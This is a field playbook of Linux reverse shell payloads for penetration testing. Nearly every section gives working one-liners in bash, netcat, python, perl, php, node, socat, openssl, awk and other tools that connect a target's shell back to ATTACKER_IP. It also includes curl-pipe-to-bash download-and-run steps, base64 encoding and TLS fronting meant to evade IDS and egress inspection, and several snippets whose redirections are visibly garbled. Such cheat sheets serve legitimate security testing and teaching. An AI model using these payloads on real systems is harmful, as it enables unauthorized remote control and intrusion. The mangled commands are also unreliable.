# Linux Reverse Shells — Field Playbook

## Preconditions & Environment Setup

**When to use:** Any time you have command execution on a Linux host and need an interactive session back to your listener.

Before selecting a payload, establish what the target actually has.

1. Enumerate interpreters and utilities available on the target.

```bash
for s in sh bash ash bsh csh ksh zsh pdksh tcsh dash busybox nc ncat netcat socat telnet whois finger openssl python python2 python3 perl ruby php lua node gawk awk javac go curl wget; do command -v $s 2>/dev/null; done
```

2. Enumerate BusyBox applets (covers embedded/IoT targets with no standalone binaries).

```bash
busybox --list-full 2>/dev/null | grep -E '(^|/)(nc|sh|awk|telnet)$'
```

3. Confirm outbound reachability from the target to your listener port before blaming the payload.

```bash
# on target
timeout 5 bash -c 'cat < /dev/tcp/ATTACKER_IP/PORT' ; echo "rc=$?"
```

4. Confirm the listener is bound and reachable from your own host.

```bash
# on attacker
nc -lvp PORT
```

5. Use a non-standard high port (e.g. 4444, 55600) and expect only ~3 retries — fall through to the next technique on failure.

6. Never assume a reverse shell is a TTY. Probe after connect:

```bash
tty; echo $SHELL; id; pwd
```

---

## Bash `/dev/tcp`

**When to use:** Default first choice on any Linux host with `bash`. Requires Bash compiled with `/dev/tcp` support (stock GNU Bash on Debian/Ubuntu/RHEL and derivatives). No external binaries needed.

1. Start the listener.

```bash
# attacker
nc -lvp 4444
```

2. Send the payload (one-liner).

```bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
```

3. If the target has `curl` and outbound HTTPS is allowed, use the hosted one-liner.

```bash
curl https://reverse-shell.sh/ATTACKER_IP:4444 | bash
```

4. For a more stable connection, wrap the inner shell.

```bash
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
```

5. If `bash` is restricted, the same trick works under other shells — test `sh`, `ash`, `bsh`, `csh`, `ksh`, `zsh`, `pdksh`, `tcsh`.

### Bash UDP variant

**When to use:** Only when TCP egress is blocked but UDP egress is open.

```bash
bash -i >& /dev/udp/127.0.0.1/4242 0>&1
```

### Bash loop / pipe-read variant

**When to use:** When `/dev/tcp` write-only redirection is detected but reads fail.

```bash
exec 5<>/dev/tcp/ATTACKER_IP/PORT ; while read line 0 &5 >&5; done
```

```bash
0</dev/tcp/ATTACKER_IP/PORT ; sh &196 2>&196
```

### Symbol-safe short form

**When to use:** When WAF/IDS blocks the literal string `/dev/tcp`.

```bash
(sh)0>/dev/tcp/10.10.10.10/9091
```

```bash
# after getting the previous shell to get the output to execute
exec >&0
```

### Base64-wrapped bash

**When to use:** When `/dev/tcp` is filtered. Requires `base64` on the target. Generate locally, paste result.

```bash
# on attacker — generate
echo "bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'" | base64 -w0
```

Literal example payload:

```
echo bm9odXAgYmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC44LjQuMTg1LzQ0NDQgMD4mMScK | base64 -d | bash 2>/dev/null
```

---

## Staging the Shell via a File

**When to use:** When the command line is length-limited, logged in full, or the RCE primitive only accepts a simple command.

1. Write and execute in one shot.

```bash
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1' > /tmp/sh.sh; bash /tmp/sh.sh;
```

2. Or download a staged script.

```bash
wget http://ATTACKER_IP/shell.sh -P /tmp; chmod +x /tmp/shell.sh; /tmp/shell.sh
```

---

## Forward Shell (over existing RCE)

**When to use:** Outbound connections are blocked (firewall/NAT/egress filter) but you already have a request-driven RCE channel.

### toboggan

**When to use:** You want a semi-interactive session wrapping an HTTP-based command execution primitive.

1. Install the tool on your workstation.

```bash
pip install toboggan
```

2. Create a backend module exposing `execute(command, timeout) -> str`. Example for an HTTP endpoint that executes a JWT-embedded command:

```python
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
# Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
token = jwt.encode(
{"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
)

response = httpx.get(
url="https://vulnerable.io:3200",
headers={"Authorization": f"Bearer {token}"},
timeout=timeout,
# ||BURP||
verify=False,
)

# Check if the request was successful
response.raise_for_status()

return response.text
```

3. Start the interactive session against your module.

```bash
toboggan nix.py
```

4. Alternative backends: `toboggan --request burp_request.xml` (Burp Suite) or `toboggan --exec-wrapper '<command_template>'`.

### forward-shell (IppSec)

**When to use:** Python forward shell that polls output; supports an in-band `upgrade` command for a full PTY.

1. Edit the implementation for: target URL, payload prefix/suffix, and delivery channel (headers, body, extra params).
2. Run it and issue commands; `upgrade` requests a PTY.
3. Note: output polls at roughly 1.3-second intervals — this is a latency, not a hang.

---

## Netcat

**When to use:** `nc` is present (OpenBSD or traditional netcat). OpenBSD `nc` has no `-e`; use `-c` or the FIFO pattern.

1. Check the variant.

```bash
nc -h 2>&1 | head -20
```

2. `-e` style (GNU netcat / ncat legacy):

```bash
nc -e /bin/sh ATTACKER_IP 4444
```

3. Blind (no `-e` required):

```bash
nc ATTACKER_IP 4444 | /bin/sh
```

4. FIFO pattern (works with OpenBSD `nc`, gives interactive-ish behaviour):

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP 4444 >/tmp/f
```

5. Pipe-back double channel:

```bash
nc ATTACKER_IP 4444 | /bin/bash | nc ATTACKER_IP 4444
```

6. mknod variant (no FIFO support in the shell):

```bash
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0 1>/tmp/bkpipe
```

---

## BusyBox netcat

**When to use:** Embedded/IoT targets where the only shell available is BusyBox. Requires the `nc` applet to be compiled in.

1. Confirm the applet exists.

```bash
busybox --list-full | grep -E '(^|/)nc$'
```

2. Use it.

```bash
busybox nc -e /bin/sh ATTACKER_IP 4444
```

```bash
busybox nc -e sh ATTACKER_IP 4444
```

3. If `-e` misbehaves, use the BusyBox FIFO variant.

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|busybox nc ATTACKER_IP 4444 >/tmp/f
```

---

## gsocket

**When to use:** You want a stable, encrypted, history-enabled channel with a single download-and-run step. Requires outbound HTTPS to `gsocket.io`.

1. Review deployment instructions at `https://www.gsocket.io/deploy/` for current syntax.
2. Deploy.

```bash
bash -c "$(curl -fsSL gsocket.io/x)"
```

---

## Telnet

**When to use:** `nc` absent but `telnet` present. Traffic is plaintext and often inspected; expect to see garbage.

1. Blind shell.

```bash
telnet ATTACKER_IP 4444 | /bin/sh
```

2. FIFO variant.

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet ATTACKER_IP 4444 >/tmp/f
```

3. Double channel.

```bash
telnet ATTACKER_IP 4444 | /bin/bash | telnet ATTACKER_IP 4444
```

4. mknod variant.

```bash
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0 1>/tmp/bkpipe
```

---

## Whois

**When to use:** No `nc`/`telnet`, but a `whois` client exists and the target can reach port 43 on your host.

1. Attacker: serve the shell over whois.

```bash
while true; do nc -l 43; done
```

2. Victim: loop the query result back as commands.

```bash
export X=Connected; while true; do X=`eval $(whois -h -p "Output: $X")`; sleep 1; done
```

3. Command framing: type the command, press Enter, then press CTRL+D to terminate STDIN.

---

## Finger

**When to use:** `finger` client present; target can reach port 79 on your host.

1. Attacker: listener.

```bash
while true; do nc -l 79; done
```

2. Victim: single-host variant.

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@ATTACKER_IP 2> /dev/null')`; sleep 1; done
```

3. Victim: multi-host variant (parse the banner line that starts with `!`).

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@ATTACKER_IP 2> /dev/null | grep '!'|sed 's/^!//')`; sleep 1; done
```

4. Command framing: write the command, press Enter, then CTRL+D to close STDIN.

---

## Python

**When to use:** `python`/`python3` present. Preferred over shell tricks because it can allocate a PTY for a full TTY.

1. Environment-variable variant (keeps the payload short; PTY spawn).

```bash
export RHOST="ATTACKER_IP";export RPORT=4444;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
```

2. Plain variant.

```bash
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

3. IPv6 variant.

```bash
python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect(("dead:beef:2::125c",4343,0,2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/sh");'
```

---

## Perl

**When to use:** `perl` present, `nc` absent.

1. Socket-based one-liner.

```bash
perl -e 'use Socket;$i="ATTACKER_IP";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

2. IO::Socket fork variant.

```bash
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"[IPADDR]:[PORT]");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

---

## Ruby

**When to use:** `ruby` present (older Rails/JRuby-era apps, some containers).

1. `exec` variant — the socket fd is inherited by the child shell.

```bash
ruby -rsocket -e'f=TCPSocket.open("ATTACKER_IP",4444).to_i;exec sprintf("/bin/sh -i &%d 2>&%d",f,f,f)'
```

2. Fork variant — reads commands line-by-line and streams output back.

```bash
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

---

## PHP

**When to use:** The RCE surface is PHP (file upload, LFI, deserialization, CMS plugin).

1. `exec` — assumes the socket lands on file descriptor 3; the connection may reach the listener and close immediately if the assumption fails.

```bash
php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/sh -i &3 2>&3");'
```

2. `proc_open` — descriptor-agnostic; preferred when descriptor 3 is wrong.

```php
<?php
$sock = fsockopen("ATTACKER_IP", 4444);
$proc = proc_open("/bin/sh -i", array(0 => $sock, 1 => $sock, 2 => $sock), $pipes);
?>
```

3. Hybrid: PHP opens the socket, bash runs the shell via `/dev/tcp`.

```php
<?php
$sock = fsockopen("ATTACKER_IP", 4444);
$payload = "exec 3<>/dev/tcp/ATTACKER_IP/4444; /dev/tcp/10.10.14.8/4444 0>&1";
proc_open($payload, array(0 => $sock, 1 => $sock, 2 => $sock), $pipes);
?>
```

---

## Java / Groovy

**When to use:** RCE inside a JVM — JSP upload, deserialization gadget, JNDI-adjacent foothold.

1. Java `Runtime.exec` over `/dev/tcp` (requires bash on the host).

```
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/ATTACKING-IP/80;cat &5 >&5; done"] as String[])
p.waitFor()
```

2. Groovy variant (also usable for Java/JBang/JShell contexts):

```
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

Change `host`/`port` to your listener and set `cmd` to `/bin/sh` (or `/bin/bash -i`) on Linux.

---

## Ncat

**When to use:** `ncat` is present. Gives clean TLS, exec, and proxy support.

1. Encrypted pair.

```bash
# victim
ncat --ssl -c "bash -i 2>&1" ATTACKER_IP 4444
```

```bash
# attacker
ncat -l --ssl 4444
```

2. Through an explicit outbound proxy (HTTP CONNECT or SOCKS5).

**Preconditions:** target can reach the proxy but cannot reach your listener directly; the proxy must permit a tunnel to your host:port. CONNECT only forwards bytes after setup — the payload is not HTTP and is not encrypted merely because it uses an HTTP proxy.

```bash
# Attacker: expose a listener reachable from the proxy
ncat -l 443
```

```bash
# Target: HTTP CONNECT proxy (default proxy type)
ncat --proxy PROXY_HOST:PROXY_PORT --proxy-type http --exec "/bin/sh -i" ATTACKER_IP 443
```

```bash
# Target: use this instead for a SOCKS5 proxy
ncat --proxy PROXY_HOST:PROXY_PORT --proxy-type socks5 --exec "/bin/sh -i" ATTACKER_IP 443
```

3. Authenticated proxy: use `--proxy-auth user:pass` or the `NCAT_PROXY_AUTH` environment variable (keeps credentials out of `ps`).
4. DNS: the proxy resolves destination hostnames by default. Add `--proxy-dns local` only when the target must resolve locally.
5. If the proxy enforces TLS or non-CONNECT application protocols, port 443 alone does not disguise a raw shell — use an encrypted transport (see OpenSSL/Socat) or a WebSocket-based tunnel.

---

## Golang

**When to use:** `go` is available on the target (rare, but common in build/CI hosts) — useful when `nc` is absent.

```bash
echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","ATTACKER_IP:4444");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go
```

---

## Lua

**When to use:** `lua` present — Lua-embedded appliances, OpenResty/nginx Lua modules, game servers.

1. Linux, `lua` with LuaSocket.

```bash
lua -e "require('socket');require('os');t=socket.tcp();t:connect('ATTACKER_IP','4444');os.execute('/bin/sh -i &3 2>&3');"
```

2. Full command loop (Windows & Linux), `lua5.1` style.

```bash
lua5.1 -e 'local host, port = "ATTACKER_IP", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, "r") local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

---

## NodeJS

**When to use:** RCE inside a Node application (prototype pollution, template injection, unsafe `child_process` usage).

1. Spawn a shell, pipe both directions.

```javascript
(function(){
var net = require("net"),
cp = require("child_process"),
sh = cp.spawn("/bin/sh", []);
var client = new net.Socket();
client.connect(8080, "10.17.26.64", function(){
client.pipe(sh.stdin);
sh.stdout.pipe(client);
sh.stderr.pipe(client);
});
return /a/; // Prevents the Node.js application form crashing
})();
```

2. Short forms.

```javascript
require('child_process').exec('nc -e /bin/sh ATTACKER_IP 4444')
```

```javascript
require('child_process').exec("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/6767 0>&1'")
```

3. Legacy `mainModule.require` form (older Node).

```javascript
-var x = global.process.mainModule.require
-x('child_process').exec('nc ATTACKER_IP 4444 -e /bin/bash')
```

4. Constructor-string abuse (when the sink only accepts string expressions).

```javascript
"".sub.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
```

```javascript
"".__proto__.constructor.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
```

5. Legacy `process.binding` filesystem access (very old Node).

```javascript
var fs = this.process.binding('fs');
var fs = process.binding('fs');
```

---

## Zsh (built-in TCP)

**When to use:** `zsh` is the only available shell. Requires the `zsh/net/tcp` module (present in standard zsh builds). No external binaries.

```bash
zsh -c 'zmodload zsh/net/tcp; ztcp ATTACKER_IP 4444; zsh -i &$REPLY 2>&$REPLY'
```

---

## rcat (rustcat)

**When to use:** You want a modern netcat replacement with history and tab completion. Client binary must be fetched to the target (needs outbound HTTPS to GitHub) or pre-staged.

1. Attacker: interactive listener.

```bash
rcat listen -ib 55600
```

2. Victim: download the release binary and connect back with a shell.

```bash
curl -L https://github.com/robiot/rustcat/releases/download/v3.0.0/rcat-v3.0.0-linux-x86_64 -o /tmp/rcat \
&& chmod +x /tmp/rcat \
&& /tmp/rcat connect -s /bin/bash 55600
```

3. Flags: `-ib` for interactive bind listener; `-s` selects the shell executable used by `connect`.
4. Match architecture to the target (x86_64 example above; use `aarch64`/`arm` builds as needed).

---

## pwncat-cs

**When to use:** You already have a raw reverse shell but want a usable interactive session — pwncat-cs takes over the connection and attempts to install a remote PTY.

1. Install on your workstation.

```bash
python3 -m pip install --user pwncat-cs
```

2. Catch the plain shell.

```bash
pwncat-cs -lp 4444
```

3. Victim: reuse any payload from this playbook.

```bash
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
```

4. For encrypted channels pair `ssl-bind`/`ssl-connect` with `ncat --ssl` or `socat OPENSSL:` payloads.

---

## revsh (encrypted, pivot-ready)

**When to use:** You need a full TTY plus encrypted transport and optional reverse-VPN-style pivoting. Requires a C toolchain and OpenSSL headers on your build host.

1. Build.

```bash
git clone https://github.com/emptymonkey/revsh && cd revsh && make
```

2. Attacker: controller/listener.

```bash
revsh -c 0.0.0.0:443
```

3. Victim: connect back over the encrypted tunnel.

```bash
./revsh ATTACKER_IP:443
```

4. Flags:
   - `-b` bind-shell mode — must be enabled on both ends.
   - `-D [LHOST:]LPORT` or `-B [RHOST:]RPORT` — dynamic SOCKS 4/4a/5 forwarding.
   - `-x` — disables automatic proxy setup, including the default TUN/TAP configuration.
5. Encryption hides shell traffic but does not itself bypass network policy; egress rules still apply.

---

## OpenSSL TLS Shell

**When to use:** Egress inspection blocks plaintext shell patterns but the target can reach your host over TLS. Requires `openssl` on the target.

1. Attacker: generate a self-signed cert and run a TLS server.

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port 4444
```

2. Victim: one-port TLS shell using a named pipe.

```bash
mkfifo /tmp/.s; /bin/sh -i &1 | openssl s_client -quiet -connect ATTACKER_IP:4444 >/tmp/.s; rm /tmp/.s
```

3. Victim: with SNI + hostname validation so the connection blends with a fronted TLS service.

```bash
mkfifo /tmp/.s; /bin/sh -i &1 | openssl s_client -quiet -servername FRONTED_HOST -verify_return_error -verify_hostname FRONTED_HOST -connect ATTACKER_IP:4444 >/tmp/.s; rm /tmp/.s
```

4. Classic two-listener pattern for separated input/output channels.

```bash
#Linux
openssl s_client -quiet -connect ATTACKER_IP:4444 |/bin/bash|openssl s_client -quiet -connect ATTACKER_IP:4445
```

```bash
#Windows
openssl.exe s_client -quiet -connect ATTACKER_IP:4444 |cmd.exe|openssl s_client -quiet -connect ATTACKER_IP:4445
```

---

## Socat

**When to use:** `socat` present — best single option for a real PTY (`pty` option) and for TLS via `OPENSSL:`. Static binaries are available from `https://github.com/andrew-d/static-binaries`.

1. Bind shell (victim listens, you connect).

```bash
# victim
socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
```

```bash
# attacker
socat FILE:`tty`,raw,echo=0 TCP:ATTACKER_IP:1337
```

2. Reverse shell (you listen, victim connects) — use this for the cleanest PTY.

```bash
# attacker
socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
```

```bash
# victim
socat TCP4:ATTACKER_IP:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

3. TLS variant: replace the address spec with `OPENSSL:host:port,verify=0` on both ends.

---

## Awk / Gawk

**When to use:** Only `awk` is available (minimal images, some appliance shells).

1. gawk with the `inet/tcp` extension.

```bash
awk 'BEGIN {s = "/inet/tcp/0/ATTACKER_IP/PORT/"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

2. `gawk` script variant with a prompt.

```bash
#!/usr/bin/gawk -f

BEGIN {
Port = 8080
Prompt = "bkd> "

Service = "/inet/tcp/" Port "/0/0"
while (1) {
do {
printf Prompt |& Service
Service |& getline cmd
if (cmd) {
while ((cmd |& getline) > 0)
print $0 |& Service
close(cmd)
}
} while (cmd != "exit")
close(Service)
}
}
```

3. Precondition: `/inet/tcp` requires gawk built with the `inet` extension (default in gawk); mawk will not work.

---

## Xterm

**When to use:** The target has `xterm` and you can run an X server that accepts the connection. This gives a graphical session, not a text shell.

1. Victim connects to your X display.

```bash
xterm -display 10.0.0.1:1
```

2. Attacker: authorize the target host and start a nested X server.

```bash
# Authorize host
xhost +targetip
# Listen
Xnest :1
```

---

## Upgrading a Plain Shell to a Full TTY

**When to use:** You already have command execution but `tty` returns "not a tty" — job control, `vim`, `less`, `su`, Ctrl+C, and arrow keys will not work.

| Situation | Command on target | Precondition |
|---|---|---|
| `script` available | `script -qc /bin/sh /dev/null` | util-linux `script` |
| `python` available | `python -c 'import pty;pty.spawn("/bin/sh")'` | Python 2/3 with `pty` |
| `socat` available | `socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane` | socat |
| `script` via reverse | `script -qfc /bin/bash /dev/null` | util-linux `script` |
| `perl` available | `perl -e 'use IO::Pty; $p=IO::Pty->spawn("/bin/sh")'` | `IO::Pty` (IO::Pty on CPAN) |
| Raw shell already connected | `pwncat-cs -lp 4444` (attacker side) | Python 3 + `pip` |

1. Test the cheapest option first: `script -qc /bin/sh /dev/null`.
2. If the shell is already running and you cannot re-exec, the local `script` wrapper is the only reliable upgrade — it allocates the PTY before starting the shell.

---

## Listener Selection Summary

| Listener | Command | Notes |
|---|---|---|
| netcat (OpenBSD) | `nc -lvp 4444` | no `-e`; pair with FIFO payload |
| netcat (GNU) | `nc -lvp 4444 -e /bin/sh` | `-e` executes on connect |
| ncat | `ncat -lvp 4444` | add `--ssl` for TLS; supports `--exec` |
| socat (PTY) | `socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane` | best for interactive PTY |
| pwncat-cs | `pwncat-cs -lp 4444` | upgrades a plain shell to PTY |
| rcat | `rcat listen -ib 55600` | history + tab completion |
| OpenSSL s_server | `openssl s_server -quiet -key key.pem -cert cert.pem -port 4444` | TLS listener |
| revsh | `revsh -c 0.0.0.0:443` | encrypted tunnel + pivoting |
| whois/finger | `while true; do nc -l 43; done` / `nc -l 79` | rare-protocol channels |

---

## Troubleshooting Order

1. No connection at all → verify egress path and listener bind (`ss -lntp`), then try another protocol (TLS, UDP).
2. Connection opens, closes immediately → descriptor assumption wrong (PHP `exec` with `&3`); switch to `proc_open` or FIFO pattern.
3. Connection works, no interactivity → upgrade to PTY (see table above) and check `tty`.
4. Garbled output → raw vs cooked mode mismatch on the listener (`FILE:\`tty\`,raw,echo=0` in socat).
5. Command works but hangs on `vim`/`less` → not a TTY; run `TERM=dumb` or set `export PS1='$ '`.
6. Everything filtered → move to the encoded (`base64`), TLS (OpenSSL/socat), or third-party-binary (rcat/revsh) techniques.
